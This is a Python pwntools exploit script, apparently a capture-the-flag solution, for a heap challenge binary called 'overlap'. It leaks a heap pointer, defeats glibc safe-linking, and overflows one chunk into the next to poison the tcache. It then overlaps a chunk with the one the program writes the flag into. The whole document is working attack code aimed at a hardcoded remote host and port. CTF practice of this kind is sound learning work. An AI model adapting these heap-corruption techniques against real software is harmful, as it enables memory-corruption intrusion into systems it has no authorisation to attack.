from pwn import *
import os

# Set up binary and libc
exe = './overlap'
elf = ELF(exe)
context.binary = elf
# context.log_level = 'debug'

def start():
    # Ensure flag.txt exists for local testing
    if not os.path.exists("flag.txt"):
        with open("flag.txt", "w") as f:
            f.write("FLAG{test_local_flag}")
            
    if os.path.exists('./ld-linux-x86-64.so.2'):
        return process(['./ld-linux-x86-64.so.2', exe], env={'LD_PRELOAD':'./libc.so.6'})
    if args.REMOTE:
        return remote('46.225.117.62', 30001)
    return process(exe)

def alloc(p, size, wait=True):
    if wait:
        p.sendlineafter(b"option: \n", b"1")
    else:
        p.sendline(b"1")
    p.sendlineafter(b"size: \n", str(size).encode())

def free(p, index):
    p.sendlineafter(b"option: \n", b"2")
    p.sendlineafter(b"index (0-9): \n", str(index).encode())

def read_chunk(p, index):
    p.sendlineafter(b"option: \n", b"3")
    p.sendlineafter(b"index (0-9): \n", str(index).encode())
    data = p.recvuntil(b"Enter your option: \n", drop=True)
    if data.endswith(b'\n'):
        data = data[:-1]
    return data

def write_chunk(p, index, data):
    p.sendlineafter(b"option: \n", b"4")
    p.sendlineafter(b"index (0-9): \n", str(index).encode())
    p.recvuntil(b"Enter your text:\n")
    p.send(data)

def read_flag_trigger(p):
    p.sendlineafter(b"option: \n", b"f")

def recover_heap(leak):
    # Standard Safe Linking Decrypt: P = P ^ (P >> 12)
    res = 0
    for i in range(5):
        res = leak ^ (res >> 12)
    return res

def solve():
    # p = start()
    p = remote('46.225.117.62', 30001)

    # --- Step 1: Leak Heap Address ---
    log.info("Creating leak...")
    alloc(p, 24) # Idx 0 (Chunk A)
    alloc(p, 24) # Idx 1 (Chunk B)
    free(p, 1)
    free(p, 0)
    alloc(p, 24) # Idx 2 (Reuses Chunk A)

    leak_data = read_chunk(p, 2)
    leak_int = u64(leak_data.ljust(8, b'\x00'))
    log.info(f"Leaked FD: {hex(leak_int)}")

    # Correct Recovery Logic:
    # Leak = Encoded(Chunk B Addr)
    # Chunk B Addr = Decrypt(Leak)
    # Chunk A Addr = Chunk B Addr - 0x20
    chunk_b_addr = recover_heap(leak_int)
    user_ptr_a = chunk_b_addr - 0x20
    log.info(f"Recovered Heap Base (A): {hex(user_ptr_a)}")

    # --- Step 2: Prepare Tcache Poisoning ---
    log.info("Allocating chunks...")
    alloc(p, 24, wait=False) # Idx 3 (Overflower, Chunk B re-used)
    
    # We need: [Overflower] [Victim] [Helper] [Target]
    # Current Head is at Chunk B (Idx 3).
    # Next allocs are contiguous.
    alloc(p, 0x2b8)          # Idx 4 (Victim)
    alloc(p, 0x2b8)          # Idx 5 (Helper)
    alloc(p, 0x2b8)          # Idx 6 (Target)

    # Calculate Addresses
    addr_overflower = user_ptr_a + 0x20 # Same as Chunk B
    addr_victim = addr_overflower + 0x20
    addr_helper = addr_victim + 0x2c0
    addr_target = addr_helper + 0x2c0
    
    log.info(f"Victim Address: {hex(addr_victim)}")
    log.info(f"Target Address: {hex(addr_target)}")

    # Free Helper then Victim to setup Tcache Count = 2
    free(p, 5)
    free(p, 4)

    # Calculate Payload
    # Tcache FD pointer is stored at the beginning of User Data
    # Safe Link Key = Address of FD >> 12
    # Address of FD = addr_victim
    poison = (addr_victim >> 12) ^ addr_target
    log.info(f"Poison Payload: {hex(poison)}")

    # --- Step 3: Overflow ---
    # Write to Overflower (Idx 3). Size 0x20 chunk.
    # Overwrites Victim (Next Chunk) Header and FD.
    # Offset to Victim FD: 16 (Padding) + 8 (Prev) + 8 (Size) = 32 bytes.
    payload = b'A' * 16
    payload += p64(0) + p64(0x2c1) # Fake header for Victim
    payload += p64(poison)         # Fake FD
    
    write_chunk(p, 3, payload)

    # --- Step 4: Trigger ---
    # Alloc Idx 7. Consumes Victim. Tcache Count -> 1. Head -> Target.
    alloc(p, 0x2b8)

    # Trigger Flag Read. Consumes Target. Writes flag to it.
    log.info("Triggering flag read...")
    read_flag_trigger(p)

    # Read from Target (Idx 6)
    log.info("Reading flag...")
    flag = read_chunk(p, 6)
    log.success(f"Flag: {flag.decode(errors='ignore')}")

    p.close()

if __name__ == "__main__":
    solve()